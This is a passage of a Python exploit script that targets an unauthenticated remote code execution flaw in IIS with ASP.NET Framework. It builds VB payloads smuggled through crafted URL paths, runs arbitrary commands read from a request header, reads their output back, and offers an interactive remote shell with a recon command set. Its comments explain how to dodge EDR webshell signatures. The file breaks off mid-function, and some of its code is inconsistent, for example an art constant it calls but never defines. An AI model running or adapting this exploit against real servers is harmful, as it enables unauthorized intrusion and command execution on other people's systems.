#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
NemesIIS - CVE-2026-142748 exploit.
IIS + ASP.NET Framework unauthenticated RCE. Authorized testing only.

  python NemesIIS-CVE-2026-142748.py check --target http://192.0.2.10
  python NemesIIS-CVE-2026-142748.py exec  --target http://192.0.2.10 --cmd "whoami /all"
  python NemesIIS-CVE-2026-142748.py shell --target http://192.0.2.10
  python NemesIIS-CVE-2026-142748.py help

Author: luscious
"""

import argparse
import base64
import os
import re
import socket
import ssl
import subprocess
import sys
import threading
import time
import uuid
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urlsplit

try:
    import readline
except ImportError:  # pragma: no cover - platform dependent
    readline = None

LS = "\u2028"
LQ = "\u201c"
RQ = "\u201d"

AUTHOR = "luscious"
VERSION = "2.0.0"
SCRIPT_NAME = "NemesIIS-CVE-2026-142748.py"

RCE_PREFIX = "NEMESIIS-RCE:"
END_MARKER = "NEMESIIS-END"
OUT_FILE = "o"
ERR_FILE = "e"

CMD_HEADER = "X-C"
TOKEN_HEADER = "X-NT"

MAX_SEGMENT_DEFAULT = 260
PHYS_PATH_LIMIT = 259
DOTS_DEFAULT = 8

PATHINFO_PAD = "s" * 42
PATHINFO_QUERY = "?x"

# output read-back defaults; every command that can execute something needs
# these, because 'check --shell' hands its Namespace straight to the shell
READ_RETRIES_DEFAULT = 3
READ_DELAY_DEFAULT = 0.5

DISCLAIMER = (
    "Authorized testing only. Use against systems you own or have\n"
    "explicit written permission to test."
)

# ---------------------------------------------------------------- branding --

# Default art is pure ASCII: Braille (U+2800..U+28FF) turns into "?" boxes on
# most Windows consoles and any font without the Braille block.

# Opt-in via --art braille (needs a UTF-8 console + Braille-capable font).
AUTHOR_ART_BRAILLE = """\
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣀⡀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣾⠙⠻⢶⣄⡀⠀⠀⠀⢀⣤⠶⠛⠛⡇⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢹⣇⠀⠀⣙⣿⣦⣤⣴⣿⣁⠀⠀⣸⠇⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⣡⣾⣿⣿⣿⣿⣿⣿⣿⣷⣌⠋⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣴⣿⣷⣄⡈⢻⣿⡟⢁⣠⣾⣿⣦⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢹⣿⣿⣿⣿⠘⣿⠃⣿⣿⣿⣿⡏⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣀⠀⠈⠛⣰⠿⣆⠛⠁⠀⡀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣼⣿⣦⠀⠘⠛⠋⠀⣴⣿⠁⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⣀⣤⣶⣾⣿⣿⣿⣿⡇⠀⠀⠀⢸⣿⣏⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⣠⣶⣿⣿⣿⣿⣿⣿⣿⣿⠿⠿⠀⠀⠀⠾⢿⣿⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⣠⣿⣿⣿⣿⣿⣿⡿⠟⠋⣁⣠⣤⣤⡶⠶⠶⣤⣄⠈⠀⠀⠀⠀⠀⠀
⠀⠀⠀⢰⣿⣿⣮⣉⣉⣉⣤⣴⣶⣿⣿⣋⡥⠄⠀⠀⠀⠀⠉⢻⣄⠀⠀⠀⠀⠀
⠀⠀⠀⠸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣟⣋⣁⣤⣀⣀⣤⣤⣤⣤⣄⣿⡄⠀⠀⠀⠀
⠀⠀⠀⠀⠙⠿⣿⣿⣿⣿⣿⣿⣿⡿⠿⠛⠋⠉⠁⠀⠀⠀⠀⠈⠛⠃⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠉⠉⠉⠉⠉⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀"""

ART_STYLE = "braille"

BANNER_RULE = "=" * 62

BANNER_TITLE = (
    "  NemesIIS  -  CVE-2026-142748 Exploit",
    "  IIS + ASP.NET Framework unauthenticated RCE",
)

BANNER_META = (
    "  author  :  " + AUTHOR,
    "  version :  " + VERSION,
)

LEGAL_NOTICE = (
    "Authorized testing only. You are solely responsible for any\n"
    "legal consequences of misuse."
)

# -------------------------------------------------------------- terminal ui --

SHOW_BANNER = True
QUIET = False


def _enable_ansi_on_windows():
    if os.name != "nt":
        return
    try:
        import ctypes
        kernel32 = ctypes.windll.kernel32
        kernel32.SetConsoleMode(kernel32.GetStdHandle(-11), 7)
    except (AttributeError, OSError):
        pass


def _harden_output():
    # the author art is non-ASCII; don't explode on a cp1252 console
    for stream in (sys.stdout, sys.stderr):
        try:
            stream.reconfigure(encoding="utf-8", errors="replace")
        except (AttributeError, ValueError, OSError):
            pass


USE_COLOR = sys.stdout.isatty() and not os.environ.get("NO_COLOR")
if USE_COLOR:
    _enable_ansi_on_windows()

# encoding of the real console, captured before _harden_output() forces utf-8
_CONSOLE_ENCODING = getattr(sys.stdout, "encoding", None) or "ascii"


class _C:
    RESET = "\x1b[0m"
    BOLD = "\x1b[1m"
    DIM = "\x1b[2m"
    RED = "\x1b[91m"
    GREEN = "\x1b[92m"
    YELLOW = "\x1b[93m"
    BLUE = "\x1b[94m"
    MAGENTA = "\x1b[95m"
    CYAN = "\x1b[96m"


def colorize(text, *codes):
    if not USE_COLOR:
        return str(text)
    return "".join(codes) + str(text) + _C.RESET


def _safe_print(text, *codes):
    try:
        print(colorize(text, *codes))
    except UnicodeEncodeError:
        enc = getattr(sys.stdout, "encoding", None) or "ascii"
        print(colorize(text.encode(enc, "replace").decode(enc, "replace"), *codes))


def info(msg=""):
    if QUIET:
        return
    print(colorize("[*]", _C.CYAN), msg)


def good(msg=""):
    print(colorize("[+]", _C.GREEN, _C.BOLD), msg)


def bad(msg=""):
    print(colorize("[-]", _C.RED, _C.BOLD), msg)


def warn(msg=""):
    print(colorize("[!]", _C.YELLOW, _C.BOLD), msg)


def _art_text():
    if ART_STYLE == "braille":
        try:
            # check the ORIGINAL console encoding: _harden_output() forces
            # utf-8 on the stream, which would hide a cp1252/cp437 console
            AUTHOR_ART_BRAILLE.encode(_CONSOLE_ENCODING)
            return AUTHOR_ART_BRAILLE
        except (UnicodeEncodeError, LookupError):
            # no Braille-capable console/font - fall back instead of printing "?"
            return AUTHOR_ART_ASCII.lstrip("\n")
    return AUTHOR_ART_ASCII.lstrip("\n")


def banner():
    if not SHOW_BANNER:
        return
    print(colorize(BANNER_RULE, _C.CYAN, _C.BOLD))
    for line in _art_text().splitlines():
        _safe_print(line, _C.MAGENTA, _C.BOLD)
    print()
    for line in BANNER_TITLE:
        _safe_print(line, _C.CYAN, _C.BOLD)
    for line in BANNER_META:
        _safe_print(line, _C.GREEN)
    print(colorize(BANNER_RULE, _C.CYAN, _C.BOLD))
    for line in LEGAL_NOTICE.splitlines():
        warn(line)
    print()


class _Tee(object):
    """Duplicate stdout into a transcript file (--output)."""

    def __init__(self, *streams):
        self.streams = streams

    def write(self, data):
        for stream in self.streams:
            try:
                stream.write(data)
            except (OSError, ValueError):
                pass
        return len(data)

    def flush(self):
        for stream in self.streams:
            try:
                stream.flush()
            except (OSError, ValueError):
                pass

    def isatty(self):
        return False

    def __getattr__(self, name):
        return getattr(self.streams[0], name)


# --------------------------------------------------------------- vb payload --

# '/' '?' '\\' '#' '"' space are excluded on purpose - they break path
# segmentation or the VB source.
_SAFE = frozenset(
    "abcdefghijklmnopqrstuvwxyz"
    "ABCDEFGHIJKLMNOPQRSTUVWXYZ"
    "0123456789"
    "-._~!$'()*+,;=:@&"
)

WINSXS_PREFIX = "Windows/WinSxS/"
WINSXS_FILE_DEFAULT = os.path.join(
    os.path.dirname(os.path.abspath(__file__)), "winsxs.txt")

# Only entries verified in the field. 4.0.15805.0's default.aspx is an
# uncompressed C# page and fails as VB, so it's excluded everywhere.
WINSXS_FALLBACK = [
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_a0c3511bd585129a",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_59161a44c108e994",
]


def parse_winsxs_text(text):
    out, seen = [], set()
    for raw in text.splitlines():
        name = raw.split("#", 1)[0].strip()
        if not name or name in seen:
            continue
        seen.add(name)
        out.append(name)
    return out


def load_winsxs(path=None):
    path = path or WINSXS_FILE_DEFAULT
    try:
        with open(path, "r", encoding="utf-8") as fh:
            names = parse_winsxs_text(fh.read())
    except OSError:
        return list(WINSXS_FALLBACK)
    return names or list(WINSXS_FALLBACK)


def pct(text):
    out = []
    for ch in text:
        if ch in _SAFE:
            out.append(ch)
        else:
            for byte in ch.encode("utf-8"):
                out.append("%%%02X" % byte)
    return "".join(out)


def check_segment(text):
    for forbidden in ("/", "?", "\\", "\r", "\n", "\x00"):
        if forbidden in text:
            raise ValueError("payload contains forbidden character %r" % forbidden)
    if '"' in text:
        raise ValueError("payload contains an ASCII double quote")


def payload_lines(kind, colon=True, source="header"):
    # kind: "check" | "spawn" | "read" (exec = spawn then read)
    # colon: universal/page-cookieless need the leading colon for the weak
    #        path check; "page" can't have it (Request.Path validation -> 400)
    # source: "header" carries the cmd in X-C; "env" is for local testing only
    head = (":" if colon else "") + RQ + ",1)"

    if kind == "check":
        body = [
            "Dim r=HttpContext.Current.Response",
            "r.Write(" + LQ + RCE_PREFIX + RQ
              + " & HttpContext.Current.Request.Headers(" + LQ + TOKEN_HEADER + RQ + ")"
              + " & " + LQ + ":" + RQ + " & System.Environment.MachineName)",
            "r.End",
        ]
    elif kind == "spawn":
        # UseShellExecute=False makes CreateProcess search System32 directly;
        # PATH lookups break on hardened workers ("File not found.").
        if source == "header":
            cmd_expr = "HttpContext.Current.Request.Headers(" + LQ + CMD_HEADER + RQ + ")"
        else:
            cmd_expr = "System.Environment.GetEnvironmentVariable(" + LQ + "NC" + RQ + ")"
        body = [
            "Diagnostics.Process.Start(New Diagnostics.ProcessStartInfo("
              + LQ + "cmd" + RQ + "," + cmd_expr + ")"
              + "With{.UseShellExecute=False}).WaitForExit()",
        ]
    elif kind == "read":
        # r.End is required - without it the exception discards the buffer.
        body = [
            "Dim r=HttpContext.Current.Response",
            "Dim t=System.IO.Path.GetTempPath",
            "r.WriteFile(t & " + LQ + OUT_FILE + RQ + ")",
            "r.WriteFile(t & " + LQ + ERR_FILE + RQ + ")",
            "r.End",
        ]
    else:
        raise ValueError("unknown payload kind %r" % kind)

    lines = [
        head,
        "#If P=0",
        "End Sub",
        "Shared Sub New",
        *body,
        "End Sub",
        "Sub R(__ctrl)",
        "#Const P=1",
        "#EndIf",
    ]
    return lines


def payload_text(kind, colon=True, **kw):
    return LS.join(payload_lines(kind, colon=colon, **kw))


def _assert_segment(segment, limit):
    limit = limit or MAX_SEGMENT_DEFAULT
    if len(segment) > limit:
        raise SystemExit(
            "[!] injected segment is %d chars > %d. http.sys UrlSegmentMaxLength "
            "defaults to 260 and rejects longer URLs with 400 before IIS/ASP.NET "
            "ever sees them. Shorten the payload or override with --max-segment."
            % (len(segment), limit))


def _make_segment(body, nonce):
    # trailing ' + nonce makes VB treat everything the generator appends as a
    # comment; the nonce also keeps Shared Sub New from being reused (runs once)
    segment = body + LS + "'" + nonce
    check_segment(segment)
    return segment


def _cookieless_path(base_path, segment, suffix, pathinfo_depth):
    return (
        base_path.rstrip("/")
        + "/(X(A))/" + pct(segment)
        + suffix
        + "/" + PATHINFO_PAD
        + "/..?" + "\\.." * pathinfo_depth
        + PATHINFO_QUERY
    )


def build_path_universal(target_rel, base_path, body, nonce,
                         dots=DOTS_DEFAULT, max_segment=MAX_SEGMENT_DEFAULT):
    # body already carries the leading colon (colon=True)
    segment = _make_segment(body, nonce)
    _assert_segment(segment, max_segment)

    components = target_rel.split("/")
    # the "\\.." count must exactly match the pre-normalization segment count
    # so Request.Path collapses to "/" (bypassing the colon check) while
    # PathInfo's own reduction throws - after compilation/instantiation
    pathinfo_depth = 1 + dots + len(components) + 1

    return _cookieless_path(base_path, segment,
                            "/..." * dots + "/" + target_rel, pathinfo_depth)


def build_path_page_cookieless(page, base_path, body, nonce,
                               max_segment=MAX_SEGMENT_DEFAULT):
    # Request.Path collapses to "/", fully bypassing the maxUrlLength limit
    segment = _make_segment(body, nonce)
    _assert_segment(segment, max_segment)

    parts = page.strip("/").split("/")
    # components: fake dir(1) + "..."(1) + page segments + "?" in PathInfo
    pathinfo_depth = 1 + 1 + len(parts) + 1

    return _cookieless_path(base_path, segment,
                            "/..." + "/" + "/".join(parts), pathinfo_depth)


def build_path_page(page, base_path, body, nonce, min_segment=250,
                    max_segment=MAX_SEGMENT_DEFAULT):
    # VulnCheck approach: needs an existing .aspx that compiles as VB.
    # min_segment pads the fake dir so the physical path exceeds
    # PHYS_PATH_LIMIT and hits the weak path check.
    raw = _make_segment(body, nonce)
    segment = "A" * max(0, min_segment - len(raw)) + raw
    _assert_segment(segment, max_segment)

    return (base_path.rstrip("/") + "/" + pct(segment)
            + "/..%20/" + page.lstrip("/"))


# ------------------------------------------------------------------ network --

def _recv_all(sock, timeout):
    sock.settimeout(timeout)
    chunks = []
    while True:
        try:
            data = sock.recv(65536)
        except (socket.timeout, OSError):
            break
        if not data:
            break
        chunks.append(data)
    return b"".join(chunks)


def _dechunk(body):
    out, rest = [], body
    while rest:
        line, _, rest = rest.partition(b"\r\n")
        try:
            size = int(line.split(b";", 1)[0], 16)
        except ValueError:
            return body
        if size == 0:
            return b"".join(out)
        out.append(rest[:size])
        rest = rest[size + 2:]
    return b"".join(out)


class NetError(Exception):
    pass


# create_default_context() re-enumerates the Windows cert store every call;
# cache one context per verify mode.
_TLS_CONTEXT = {}


def _tls_context(verify):
    ctx = _TLS_CONTEXT.get(bool(verify))
    if ctx is None:
        ctx = ssl.create_default_context()
        if not verify:
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
        _TLS_CONTEXT[bool(verify)] = ctx
    return ctx


def _proxy_connect(conn, host, port):
    try:
        conn.sendall(("CONNECT %s:%d HTTP/1.1\r\nHost: %s:%d\r\n\r\n"
                      % (host, port, host, port)).encode("ascii"))
        resp = bytearray()
        while b"\r\n\r\n" not in resp:
            chunk = conn.recv(4096)
            if not chunk:
                break
            resp += chunk
    except OSError as exc:
        conn.close()
        raise NetError("proxy CONNECT failed: %s" % exc)


def _connect(host, port, timeout):
    try:
        return socket.create_connection((host, port), timeout=timeout)
    except socket.gaierror as exc:
        raise NetError("cannot resolve host %s: %s" % (host, exc))
    except socket.timeout:
        raise NetError("connect %s:%d timed out (%.0fs) - check network/firewall/port"
                       % (host, port, timeout))
    except ConnectionRefusedError:
        raise NetError("connect %s:%d refused - port closed or firewalled"
                       % (host, port))
    except OSError as exc:
        raise NetError("connect %s:%d failed: %s" % (host, port, exc))


def http_request(target, path, headers=None, timeout=15.0,
                 verify_tls=False, proxy=None):
    parts = urlsplit(target)
    if parts.scheme not in ("http", "https") or not parts.hostname:
        raise SystemExit("target must be an http(s)://host[:port] URL")

    tls = parts.scheme == "https"
    host = parts.hostname
    port = parts.port or (443 if tls else 80)

    lines = [
        "GET " + path + " HTTP/1.1",
        "Host: " + parts.netloc,
        "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
        "Accept: */*",
        "Accept-Encoding: identity",
        "Connection: close",
    ]
    for name, value in (headers or {}).items():
        lines.append("%s: %s" % (name, value))
    request = ("\r\n".join(lines) + "\r\n\r\n").encode("ascii")

    if proxy:
        phost, _, pport = proxy.partition(":")
        conn = _connect(phost, int(pport or 8080), timeout)
        if tls:
            _proxy_connect(conn, host, port)
    else:
        conn = _connect(host, port, timeout)

    try:
        if tls:
            ctx = _tls_context(verify_tls)
            try:
                conn = ctx.wrap_socket(conn, server_hostname=host)
            except ssl.SSLCertVerificationError as exc:
                raise NetError(
                    "TLS certificate verification failed: %s\n"
                    "    only checked because --verify-tls was passed." % exc)
            except ssl.SSLError as exc:
                raise NetError(
                    "TLS handshake failed: %s\n"
                    "    target may only support TLS 1.0/1.1, disabled by local OpenSSL." % exc)
            except OSError as exc:
                raise NetError(
                    "connection dropped during TLS handshake: %s\n"
                    "    proxy/middlebox may have accepted CONNECT without forwarding." % exc)
        conn.settimeout(timeout)

        try:
            conn.sendall(request)
        except OSError as exc:
            raise NetError("send failed: %s" % exc)

        return _recv_all(conn, timeout)
    finally:
        try:
            conn.close()
        except OSError:
            pass


def split_response(raw):
    head, _, body = raw.partition(b"\r\n\r\n")
    if b"transfer-encoding: chunked" in head.lower():
        body = _dechunk(body)
    return head.decode("latin-1"), body


# ------------------------------------------------------------------ plumbing --

def candidate_dirs(args):
    explicit = list(getattr(args, "winsxs", None) or [])
    if explicit:
        return explicit
    return load_winsxs(getattr(args, "winsxs_file", None))


def send_attempt(args, target_rel, nonce, headers, body, technique):
    limit = getattr(args, "max_segment", MAX_SEGMENT_DEFAULT)
    if technique == "page":
        path = build_path_page(args.page, args.base_path, body, nonce,
                               max_segment=limit)
    elif technique == "page-cookieless":
        path = build_path_page_cookieless(args.page, args.base_path, body, nonce,
                                          max_segment=limit)
    else:
        path = build_path_universal(target_rel, args.base_path, body, nonce,
                                    dots=getattr(args, "dots", DOTS_DEFAULT),
                                    max_segment=limit)

    if args.dry_run:
        print("GET " + path)
        return None

    raw = http_request(args.target, path, headers=headers, timeout=args.timeout,
                       verify_tls=getattr(args, "verify_tls", False),
                       proxy=args.proxy)
    head, payload = split_response(raw)
    status = head.split("\r\n", 1)[0] if head else "(no response)"

    if args.verbose:
        print("--- response head ---")
        print(head)
        print("--- body (%d bytes) ---" % len(payload))
        print(payload[:800].decode("latin-1", "replace"))

    return status, payload, path


def diagnose(status, body_text=""):
    body = body_text or ""

    if "IpRestrictionModule" in body:
        return ("IpRestrictionModule denied the request at BeginRequest "
                "(0x80070005) - source IP is not on the allowlist. The request "
                "never reached ASP.NET; use an allowed subnet.")
    if "RequestFilteringModule" in body:
        return ("RequestFilteringModule rejected the request - check "
                "requestFiltering rules (fileExtensions, hiddenSegments, "
                "denyUrlSequences).")
    if "UrlAuthorizationModule" in body:
        return "UrlAuthorizationModule denied this path (web.config authorization rules)."
    if "CustomErrorModule" in body or "httpErrors" in body:
        return "Response rewritten by httpErrors/customErrors; original status hidden."

    if "302" in status:
        return ("302 redirect. To a login page = auth required (compilation "
                "happens after AuthorizeRequest); to an error page like "
                "errorFE.aspx = file not found, usually targetFramework >= 4.6.2 "
                "so '...' is no longer treated as '..'.")
    if "400" in status:
        return ("400 Bad Request - rejected by http.sys/ASP.NET. Possibly "
                "targetFramework >= 4.6.2 (legacy path handling off), "
                "maxUrlLength lowered, or not ASP.NET Framework at all.")
    if "404" in status:
        return ("404 - traversal didn't land on a real page. Most likely the "
                "WinSxS directory name doesn't match; pin it with --winsxs "
                "(enumerate on the target with "
                "dir C:\\Windows\\WinSxS\\*aspnet_webadmin*). With --technique "
                "page, the physical path must also exceed %d chars or the "
                "weak path check never triggers." % PHYS_PATH_LIMIT)
    if "500" in status:
        return ("500 - page parsed but compilation/execution failed. Payload "
                "may not have compiled, or the target is patched (post "
                "2026-12-08).")
    if "403" in status:
        return "403 - denied at the IIS layer; check requestFiltering / WAF rules."
    return "No hit. Use --verbose to inspect the raw response."


def resolve_targets(args):
    if args.technique in ("page", "page-cookieless"):
        return [""]
    if args.page_path:
        return [args.page_path]
    out = []
    for entry in candidate_dirs(args):
        entry = entry.replace("\\", "/")
        if entry.startswith(WINSXS_PREFIX) or "/" in entry:
            out.append(entry)
        else:
            out.append(WINSXS_PREFIX + entry + "/default.aspx")
    return out


def needs_colon(technique):
    return technique != "page"


def _order_targets(targets, pinned):
    if not pinned or pinned not in targets:
        return list(targets)
    return [pinned] + [t for t in targets if t != pinned]


def _send(args, target_rel, nonce, headers, body, technique, tries=2):
    # TLS handshake drops / connection resets are common (~1/24 observed on
    # one target); one retry covers most jitter without aborting the scan.
    last = None
    for _ in range(tries):
        try:
            return send_attempt(args, target_rel, nonce, headers, body, technique)
        except NetError as exc:
            last = exc
    raise last


class ProbeResult(object):
    __slots__ = ("ok", "hostname", "hit", "counts", "last_body", "aborted",
                 "error")

    def __init__(self):
        self.ok = False
        self.hostname = ""
        self.hit = None
        self.counts = {}
        self.last_body = ""
        self.aborted = False
        self.error = ""


class RunResult(object):
    __slots__ = ("ok", "out", "err", "status", "tried", "viable", "body", "hit")

    def __init__(self):
        self.ok = False
        self.out = ""
        self.err = ""
        self.status = ""
        self.tried = 0
        self.viable = 0
        self.body = ""
        self.hit = None


def probe(args, announce=True):
    """check-only probe: sends the marker payload, never executes anything.

    announce=False silences every print so a worker thread can decide its own
    output (see cmd_mass)."""
    result = ProbeResult()
    nonce = args.nonce or uuid.uuid4().hex[:8]
    token = uuid.uuid4().hex
    body = payload_text("check", colon=needs_colon(args.technique))
    targets = resolve_targets(args)

    max_candidates = getattr(args, "max_candidates", 0) or 0
    if max_candidates > 0:
        targets = targets[:max_candidates]

    def _silent(*_a, **_k):
        return None

    log_info = info if announce else _silent
    log_good = good if announce else _silent
    log_warn = warn if announce else _silent
    log_bad = bad if announce else _silent

    log_info("target   : %s" % args.target)
    log_info("technique: %s" % args.technique)
    log_info("token    : %s" % token)
    log_info("candidates: %d" % len(targets))

    net_fails = 0
    for target_rel in targets:
        label = target_rel or args.page or "(webroot page)"
        try:
            response = _send(args, target_rel, nonce,
                             {TOKEN_HEADER: token}, body, args.technique)
            net_fails = 0
        except NetError as exc:
            # one flaky candidate shouldn't kill the scan; 3 in a row means
            # the target is likely down
            net_fails += 1
            result.error = str(exc).splitlines()[0]
            log_warn("%s network error (skipped): %s"
                     % (label, str(exc).splitlines()[0]))
            if net_fails >= 3:
                log_bad("3 consecutive candidates failed at the network layer; "
                        "target may be unstable or unreachable")
                result.aborted = True
                break
            continue

        if response is None:
            continue

        status, payload, _ = response
        text = payload.decode("latin-1", "replace")
        result.last_body = text
        log_info("%s -> %s" % (label, status))
        result.counts[status] = result.counts.get(status, 0) + 1

        marker = RCE_PREFIX + token + ":"
        if marker in text:
            name = text.split(marker, 1)[1]
            name = re.split(r"[\s<>&\"']", name, maxsplit=1)[0]
            result.ok = True
            result.hostname = name
            result.hit = target_rel
            log_good("VULNERABLE  hostname=%s"
                     % colorize(name, _C.GREEN, _C.BOLD))
            return result

        if args.stop_on_first:
            break

    return result


def decode_console(data):
    for enc in ("utf-8", "cp936", "cp437", "cp1252"):
        try:
            return data.decode(enc)
        except UnicodeDecodeError:
            continue
    return data.decode("latin-1", "replace")


def _build_cmdline(command):
    # redirection happens on the target; '>' and '\\' are unrestricted in a
    # header. No "2>&1" - several EDRs flag it as a webshell signature and
    # return Win32 "Access is denied", so stdout/stderr go to two separate
    # %TEMP% files instead.
    redirect = (" > %TEMP%\\" + OUT_FILE
                + " 2> %TEMP%\\" + ERR_FILE)

    return ("/c (" + command + ")" + redirect
            + " & echo " + END_MARKER + ">>%TEMP%\\" + OUT_FILE)


def _run_once(args, targets, spawn_body, read_body, command):
    # one execution = two requests (spawn / read), so each command triggers
    # two dynamic compilations. body is the last failed response for
    # diagnosis (e.g. IIS's detailed 404.503 error page).
    result = RunResult()
    cmdline = _build_cmdline(command)

    net_fails = 0
    for target_rel in targets:
        result.tried += 1
        try:
            status1, payload1, _ = _send(args, target_rel,
                                         uuid.uuid4().hex[:8],
                                         {CMD_HEADER: cmdline}, spawn_body,
                                         args.technique)
            net_fails = 0
        except NetError as exc:
            net_fails += 1
            result.status = str(exc).splitlines()[0]
            if net_fails >= 3:
                bad("3 consecutive candidates failed at the network layer; "
                    "target may be unstable or unreachable")
                break
            continue
        result.status = status1
        result.body = decode_console(payload1)

        # only 200/500 mean the page compiled (500 = "leading .." thrown after
        # the process already ran); skip the read-back retries otherwise
        if " 200 " not in status1 and " 500 " not in status1:
            if args.stop_on_first:
                break
            continue

        result.viable += 1
        result.hit = target_rel
        read_retries = getattr(args, "read_retries", READ_RETRIES_DEFAULT)
        read_delay = getattr(args, "read_delay", READ_DELAY_DEFAULT)
        for _ in range(read_retries):
            try:
                status2, payload2, _ = _send(args, target_rel,
                                             uuid.uuid4().hex[:8], {},
                                             read_body, args.technique)
            except NetError as exc:
                result.status = str(exc).splitlines()[0]
                break
            text = decode_console(payload2)
            if END_MARKER in text:
                stdout, _, rest = text.partition(END_MARKER)
                result.ok = True
                result.out = stdout.rstrip("\r\n")
                result.err = rest.strip("\r\n")
                return result
            if " 200 " not in status2:
                break
            time.sleep(read_delay)

        if args.stop_on_first:
            break

    return result


def _report_failure(args, status, tried, viable, body=""):
    if viable == 0:
        bad("none of the %d landing candidates reached compilation "
            "(last status: %s)" % (tried, status or "(no response)"))
        bad(diagnose(status, body))
        if args.base_path in ("", "/"):
            bad("if the target is a sub-application (OWA /owa/auth, a "
                "SharePoint site path, etc.), pass --base-path.")
    else:
        bad("command executed but output wasn't read back (spawn=%s)" % status)
        bad("%TEMP% may be unwritable, the app pool may be recycling, or an "
            "EDR blocked the command line.")


# ------------------------------------------------------------------- modes --

def cmd_check(args):
    result = probe(args)

    if args.dry_run:
        return 0

    if result.ok:
        if getattr(args, "shell", False):
            return cmd_shell(args, pinned=result.hit, verified=True)
        if not getattr(args, "no_shell", False) and _can_prompt(args):
            if _ask("drop into an interactive shell?"):
                return cmd_shell(args, pinned=result.hit, verified=True)
        return 0

    warn("Vulnerability not confirmed.")
    if result.counts:
        top = max(result.counts, key=result.counts.get)
        warn("%d candidates, most common status %s (%d times)."
             % (sum(result.counts.values()), top, result.counts[top]))
        warn(diagnose(top, result.last_body))
    return 1


def cmd_exec(args):
    colon = needs_colon(args.technique)
    spawn_body = payload_text("spawn", colon=colon)
    read_body = payload_text("read", colon=colon)
    targets = resolve_targets(args)

    if args.dry_run:
        cmdline = _build_cmdline(args.cmd)
        info("--- request 1: spawn ---")
        send_attempt(args, targets[0], args.nonce or "deadbeef",
                     {CMD_HEADER: cmdline}, spawn_body, args.technique)
        info("--- request 2: read ---")
        send_attempt(args, targets[0], args.nonce or "deadbeef",
                     {}, read_body, args.technique)
        return 0

    info("target : %s" % args.target)
    info("command: %s" % args.cmd)

    result = _run_once(args, targets, spawn_body, read_body, args.cmd)
    if result.ok:
        if result.out:
            sys.stdout.write(result.out + "\n")
        if result.err:
            sys.stderr.write(result.err + "\n")
        return 0

    _report_failure(args, result.status, result.tried, result.viable, result.body)
    return 1


# ------------------------------------------------------------------- shell --

SYSINFO_CMD = (
    "whoami /all & echo. & echo === HOST === & hostname"
    " & echo === OS === & ver"
    " & echo === IP === & ipconfig /all"
    " & echo === USERS === & net user"
    " & echo === ADMINS === & net localgroup administrators"
)

SHELL_HELP = """\
  SHELL MENU
    help, ?              this menu
    exit, quit, q        close the shell
    clear, cls           clear the screen
    pwd                  show the remote working directory
    cd [dir]             change the remote working directory
    sysinfo              run the standard recon command set
    banner               reprint the banner
    !<command>           run a command on THIS machine (local)
    <anything else>      run on the target through IIS
"""

HISTORY_FILE = os.path.join(os.path.expanduser("~"), ".nemesiis_history")


def _can_prompt(args):
    try:
        return sys.stdin.isatty()
    except (AttributeError, ValueError):
        return False


def _ask(question):
    try:
        answer = input(colorize("[?]", _C.YELLOW, _C.BOLD) + " " + question + " [y/N] ")
    except (EOFError, KeyboardInterrupt):
        print()
        return False
    return answer.strip().lower() in ("y", "yes")


def _shell_prompt(cwd):
    return (colorize("iis", _C.GREEN, _C.BOLD)
            + colorize("[" + (cwd or ".") + "]", _C.CYAN)
            + colorize("> ", _C.RESET))


def _load_history():
    if readline is None:
        return
    try:
        readline.read_history_file(HISTORY_FILE)
    except (OSError, ValueError):
        pass
    try:
        readline.set_history_length(500)
    except (AttributeError, ValueError):
        pass


def _save_history():
    if readline is None:
        return
    try:
        readline.write_history_file(HISTORY_FILE)
    except (OSError, ValueError):
        pass


def _check_remote_command(command):
    for forbidden in ("\r", "\n", "\x00"):
        if forbidden in command:
            raise ValueError("command contains a control character")
    try:
        command.encode("ascii")
    except UnicodeEncodeError:
        raise ValueError("command must be ASCII (it is sent as a header value)")
    return command


def _resolve_cd(cwd, arg):
    """Resolve a 'cd' argument against the tracked remote working directory."""
    if not arg:
        return cwd or "."
    if re.match(r"^[A-Za-z]:", arg) or arg.startswith("\\\\"):
        return arg
    if arg.startswith("\\"):
        drive = cwd[:2] if re.match(r"^[A-Za-z]:", cwd or "") else ""
        return drive + arg
    base = cwd or "."
    return base.rstrip("\\") + "\\" + arg


def _extract_path(text):
    """Return the last line that looks like a Windows path, else ''."""
    for line in reversed((text or "").splitlines()):
